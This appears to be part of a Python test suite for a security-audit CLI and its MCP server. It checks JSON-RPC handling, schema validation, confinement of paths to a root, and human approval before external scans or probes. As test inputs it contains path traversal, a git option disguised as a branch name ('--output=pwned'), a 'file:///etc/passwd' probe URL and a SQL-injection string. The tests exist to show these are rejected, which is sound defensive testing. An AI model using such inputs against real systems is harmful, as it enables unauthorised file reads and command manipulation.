                self.assertAlmostEqual(v["epss"]["epss"], 0.94)
                n = len(sent)
                audit.vuln_lookup(deps, self.root / "cache", log=lambda *a: None)
                self.assertEqual(len(sent), n)  # second run served from cache
            finally:
                audit.http_json = orig
            self.assertEqual(audit.cvss3_base_score("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"), 9.8)
            self.assertEqual(audit.cvss3_base_score("CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N"), 6.1)
            self.assertIsNone(audit.cvss3_base_score("CVSS:4.0/AV:N"))
        finally:
            sys.path.pop(0)

    def test_spotcheck_record_json_and_reject_blocks_traversal(self):
        self.init()
        self.add_finding()
        p = self.run_cli("spotcheck", ".", "--record", "F-001", "--result", "pass", "--note", "checked", "--json")
        sc = json.loads(p.stdout)
        self.assertEqual(sc["done"], ["F-001"])
        outside = self.root / "outside-secret.txt"
        write(outside, "top-secret-outside-line\n")
        p = self.run_cli("reject", ".", "--candidate", "traversal", "--file", "../outside-secret.txt",
                         "--line", "1", "--reason", "test", expect=2)
        self.assertIn("outside the target", p.stderr)
        data = json.loads((self.proj / "security-audit-report" / "findings.json").read_text(encoding="utf-8"))
        self.assertEqual(data.get("rejected") or [], [])


MCP_SERVER = HERE.parent.parent / "integrations" / "mcp" / "audit_mcp.py"


@unittest.skipUnless(MCP_SERVER.is_file(), "integrations/mcp not installed")
class McpServerTest(unittest.TestCase):
    """The stdlib MCP server: JSON-RPC framing, schema validation, root confinement and consent gates."""

    setUp = AuditCliTest.setUp
    tearDown_cli = AuditCliTest.tearDown
    run_cli = AuditCliTest.run_cli

    def tearDown(self):
        for proc in getattr(self, "procs", []):
            try:
                proc.stdin.close()
                proc.wait(timeout=20)
            except Exception:
                proc.kill()
            for stream in (proc.stdout, proc.stderr):
                try:
                    stream.close()
                except Exception:
                    pass
        self.tearDown_cli()

    def start(self, *extra, elicitation=False, init=True):
        env = dict(os.environ)
        env["PYTHONIOENCODING"] = "utf-8"
        proc = subprocess.Popen([sys.executable, str(MCP_SERVER), "--root", str(self.proj), "--audit", str(AUDIT)]
                                + list(extra), stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                                stderr=subprocess.PIPE, text=True, encoding="utf-8", env=env)
        self.procs = getattr(self, "procs", []) + [proc]
        self.proc, self.ids = proc, 0
        if init:
            caps = {"elicitation": {}} if elicitation else {}
            r = self.rpc("initialize", {"protocolVersion": "2025-06-18", "capabilities": caps,
                                        "clientInfo": {"name": "test", "version": "0"}})
            self.assertEqual(r["result"]["protocolVersion"], "2025-06-18")
            self.send({"jsonrpc": "2.0", "method": "notifications/initialized"})
        return proc

    def send(self, msg):
        self.proc.stdin.write((msg if isinstance(msg, str) else json.dumps(msg)) + "\n")
        self.proc.stdin.flush()

    def recv(self):
        line = self.proc.stdout.readline()
        self.assertTrue(line, "server closed stdout; stderr:\n" + (self.proc.stderr.read() if self.proc.poll() is not None else ""))
        return json.loads(line)

    def rpc(self, method, params=None):
        self.ids += 1
        self.send({"jsonrpc": "2.0", "id": self.ids, "method": method, "params": params or {}})
        r = self.recv()
        self.assertEqual(r.get("id"), self.ids, r)
        return r

    def call(self, name, **arguments):
        return self.rpc("tools/call", {"name": name, "arguments": arguments})

    def test_handshake_framing_and_errors(self):
        self.start()
        tools = {t["name"]: t for t in self.rpc("tools/list")["result"]["tools"]}
        for name in ("modules", "init", "scan_native", "scan_plan", "deps", "db", "new_finding", "validate",
                     "finish", "status", "scan_run", "deps_online"):
            self.assertIn(name, tools)
            self.assertEqual(tools[name]["inputSchema"]["type"], "object")
        self.assertTrue(tools["status"]["annotations"]["readOnlyHint"])
        self.assertEqual(self.rpc("ping")["result"], {})
        self.assertEqual(self.rpc("no/such")["error"]["code"], -32601)
        self.send("{not json")
        self.assertEqual(self.recv()["error"]["code"], -32700)
        self.send({"jsonrpc": "2.0", "method": "notifications/whatever"})  # notifications get no reply
        self.assertEqual(self.rpc("ping")["result"], {})
        # unknown protocol version -> server answers with its own latest
        self.start(init=False)
        r = self.rpc("initialize", {"protocolVersion": "1999-01-01", "capabilities": {}})
        self.assertEqual(r["result"]["protocolVersion"], "2025-06-18")
        self.start("--no-external")
        names = {t["name"] for t in self.rpc("tools/list")["result"]["tools"]}
        self.assertNotIn("scan_run", names)
        self.assertNotIn("deps_online", names)

    def test_tools_run_audit_py_with_schema_and_root_checks(self):
        self.start()
        r = self.call("init", target=".", mode="standard")
        self.assertFalse(r["result"]["isError"], r)
        self.assertTrue((self.proj / "security-audit-report" / "findings.json").is_file())
        r = self.call("modules", target=".")
        paths = {m["path"] for m in r["result"]["structuredContent"]["modules"]}
        self.assertIn("frameworks/laravel.md", paths)
        r = self.call("new_finding", target=".", title="SQL injection in user lookup", priority="P1",
                      status="Probable", cwe=["CWE-89"], owasp=["A05"],
                      file="app/Http/Controllers/UserController.php", line=5,
                      trace=["UserController.php:4 - $_GET[id] enters", "UserController.php:5 - into the query"],
                      refutation="no cast, no binding, no middleware", impact="read any row", fix="bind it")
        self.assertFalse(r["result"]["isError"], r)
        self.assertIn("F-001", r["result"]["content"][0]["text"])
        v = self.call("validate", target=".")["result"]
        self.assertFalse(v["isError"], v)
        self.assertEqual(v["structuredContent"]["findings"], 1)
        st = self.call("status", target=".")["result"]["structuredContent"]
        self.assertTrue(st["initialised"])
        # schema validation happens before audit.py runs
        self.assertEqual(self.call("new_finding", target=".", title="x")["error"]["code"], -32602)
        self.assertEqual(self.call("init", target=".", mode="yolo")["error"]["code"], -32602)
        self.assertEqual(self.call("status", target=".", evil=True)["error"]["code"], -32602)
        self.assertEqual(self.call("nope", target=".")["error"]["code"], -32602)
        self.assertEqual(self.call("scan_run", target=".", tools=["semgrep,trivy"])["error"]["code"], -32602)
        self.assertEqual(self.call("scan_run", target=".", tools=["--all"])["error"]["code"], -32602)
        # values starting with '-' must not be misinterpreted as CLI flags
        r = self.call("new_finding", target=".", title="- Leading dash title", priority="P2",
                      status="Probable", cwe=["CWE-89"], owasp=["A05"],
                      file="app/Http/Controllers/UserController.php", line=5,
                      trace=["UserController.php:5 - sink"],
                      refutation="- no binding", impact="- read rows", fix="--bind parameters")
        self.assertFalse(r["result"]["isError"], r)
        # targets are confined to --root
        err = self.call("status", target=str(self.root))["error"]
        self.assertIn("outside the allowed roots", err["message"])
        self.assertIn("outside", self.call("init", target="../")["error"]["message"])
        # compare reads a second path (the baseline): it is confined to --root as well
        outside = self.root / "old-report"
        outside.mkdir()
        write(outside / "findings.json", json.dumps({"schema": "security-audit-findings/2", "meta": {}, "findings": []}))
        err = self.call("compare", target=".", baseline=str(outside))["error"]
        self.assertIn("baseline", err["message"])
        self.assertIn("outside the allowed roots", err["message"])
        inside = self.proj / "old-report"
        shutil.copytree(outside, inside)
        r = self.call("compare", target=".", baseline="old-report")["result"]
        self.assertFalse(r["isError"], r)
        self.assertEqual(r["structuredContent"]["counts"]["NEW"], 2)

    def test_detect_diff_probe_and_validation_plan_parity(self):
        self.start()
        tools = {t["name"]: t for t in self.rpc("tools/list")["result"]["tools"]}
        for name in ("detect", "diff", "probe"):
            self.assertIn(name, tools)
        self.assertTrue(tools["detect"]["annotations"]["readOnlyHint"])
        self.assertTrue(tools["probe"]["annotations"]["openWorldHint"])
        self.assertIn("validation_plan", tools["new_finding"]["inputSchema"]["properties"])
        r = self.call("detect", target=".")["result"]
        self.assertFalse(r["isError"], r)
        self.assertIn("hotspots", r["structuredContent"])
        self.assertFalse((self.proj / "security-audit-report").exists())  # detect writes nothing
        # diff: a base that looks like a git option never reaches git
        self.assertEqual(self.call("diff", target=".", base="--output=pwned")["error"]["code"], -32602)
        self.assertEqual(self.call("diff", target=".", base="-p")["error"]["code"], -32602)
        p = self.run_cli("diff", ".", "--base=--output=pwned", expect=2)
        self.assertIn("not an option", p.stderr)
        self.assertFalse((self.proj / "pwned...HEAD").exists())
        # validation_plan reaches findings.json
        self.call("init", target=".")
        r = self.call("new_finding", target=".", title="SQL injection in user lookup", priority="P1",
                      status="Probable", cwe=["CWE-89"], owasp=["A05"],
                      file="app/Http/Controllers/UserController.php", line=5, trace=["UserController.php:5 - sink"],
                      refutation="no binding", impact="read rows", fix="bind it",
                      validation_plan="run the PHPUnit case with id=1 OR 1=1 against the local stack")
        self.assertFalse(r["result"]["isError"], r)
        data = json.loads((self.proj / "security-audit-report" / "findings.json").read_text(encoding="utf-8"))
        self.assertIn("PHPUnit", data["findings"][0]["validation_plan"])
        # probe: refused without elicitation, never runs, and the URL must be http(s)
        self.assertEqual(self.call("probe", target=".", url="file:///etc/passwd")["error"]["code"], -32602)
        r = self.call("probe", target=".", url="http://127.0.0.1:9/")["result"]
        self.assertTrue(r["isError"])
        self.assertIn("audit.py probe", r["content"][0]["text"])
        probe_consent = self.proj / "security-audit-report" / "raw" / "_probe_consent.json"
        self.assertFalse(probe_consent.exists())
        # with elicitation: the human sees the exact URL and declines -> nothing runs
        self.start(elicitation=True)
        self.ids += 1
        self.send({"jsonrpc": "2.0", "id": self.ids, "method": "tools/call",
                   "params": {"name": "probe", "arguments": {"target": ".", "url": "http://127.0.0.1:9/"}}})
        ask = self.recv()
        self.assertEqual(ask["method"], "elicitation/create")
        self.assertIn("http://127.0.0.1:9/", ask["params"]["message"])
        self.send({"jsonrpc": "2.0", "id": ask["id"], "result": {"action": "decline"}})
        self.assertTrue(self.recv()["result"]["isError"])
        self.assertFalse(probe_consent.exists())
        # approved: it runs once (a closed local port -> every check "untested") and records how it was approved
        import socket
        with socket.socket() as sock:
            sock.bind(("127.0.0.1", 0))
            closed = sock.getsockname()[1]
        url = "http://127.0.0.1:%d/" % closed
        self.ids += 1
        self.send({"jsonrpc": "2.0", "id": self.ids, "method": "tools/call",
                   "params": {"name": "probe", "arguments": {"target": ".", "url": url}}})
        ask = self.recv()
        self.send({"jsonrpc": "2.0", "id": ask["id"], "result": {"action": "accept", "content": {"approve": True}}})
        r = self.recv()["result"]
        self.assertFalse(r["isError"], r)
        self.assertEqual({c["result"] for c in r["structuredContent"]["checks"]}, {"untested"})
        consent = json.loads(probe_consent.read_text(encoding="utf-8"))
        self.assertEqual((consent["url"], consent["authorized_by"]), (url, "owner via MCP elicitation"))
        self.start("--no-external")
        self.assertNotIn("probe", {t["name"] for t in self.rpc("tools/list")["result"]["tools"]})

    def test_external_tools_need_human_approval_via_elicitation(self):
        self.start()
        self.call("init", target=".")
        consent = self.proj / "security-audit-report" / "raw" / "_consent.json"
        # client without elicitation: refused, nothing runs
        r = self.call("scan_run", target=".", tools=["semgrep"])["result"]
        self.assertTrue(r["isError"])
        self.assertIn("Refused", r["content"][0]["text"])
        self.assertIn("audit.py scan", r["content"][0]["text"])
        self.assertFalse(consent.exists())
        r = self.call("deps_online", target=".")["result"]
        self.assertTrue(r["isError"])
        # client with elicitation: the human declines -> nothing runs
        self.start(elicitation=True)
        for tool, args in (("scan_run", {"tools": ["semgrep"]}), ("deps_online", {})):
            self.ids += 1
            self.send({"jsonrpc": "2.0", "id": self.ids, "method": "tools/call",
                       "params": {"name": tool, "arguments": dict(target=".", **args)}})
            ask = self.recv()
            self.assertEqual(ask["method"], "elicitation/create")
            self.assertIn("approve", ask["params"]["requestedSchema"]["properties"])
            if tool == "deps_online":
                self.assertIn("api.osv.dev", ask["params"]["message"])
            self.send({"jsonrpc": "2.0", "id": ask["id"], "result": {"action": "decline"}})
            r = self.recv()
            self.assertEqual(r["id"], self.ids)
            self.assertTrue(r["result"]["isError"])
            self.assertIn("declined", r["result"]["content"][0]["text"])
        self.assertFalse(consent.exists())
        # accept with approve=false is still a no
        self.ids += 1
        self.send({"jsonrpc": "2.0", "id": self.ids, "method": "tools/call",
                   "params": {"name": "scan_run", "arguments": {"target": ".", "tools": ["semgrep"]}}})
        ask = self.recv()
        self.send({"jsonrpc": "2.0", "id": ask["id"], "result": {"action": "accept", "content": {"approve": False}}})
        self.assertTrue(self.recv()["result"]["isError"])
        self.assertFalse(consent.exists())
        # the human approves scan_run -> it runs (offline; unknown/uninstalled tools fall back to native sweeps)
        self.ids += 1
        self.send({"jsonrpc": "2.0", "id": self.ids, "method": "tools/call",
                   "params": {"name": "scan_run", "arguments": {"target": ".", "tools": ["semgrep"]}}})
        ask = self.recv()
        self.send({"jsonrpc": "2.0", "method": "notifications/progress", "params": {}})  # interleaved message
        self.send({"jsonrpc": "2.0", "id": ask["id"], "result": {"action": "accept", "content": {"approve": True}}})
        r = self.recv()
        self.assertEqual(r["id"], self.ids)
        self.assertFalse(r["result"]["isError"], r)
        self.assertTrue(consent.exists())


if __name__ == "__main__":
    unittest.main(verbosity=2)
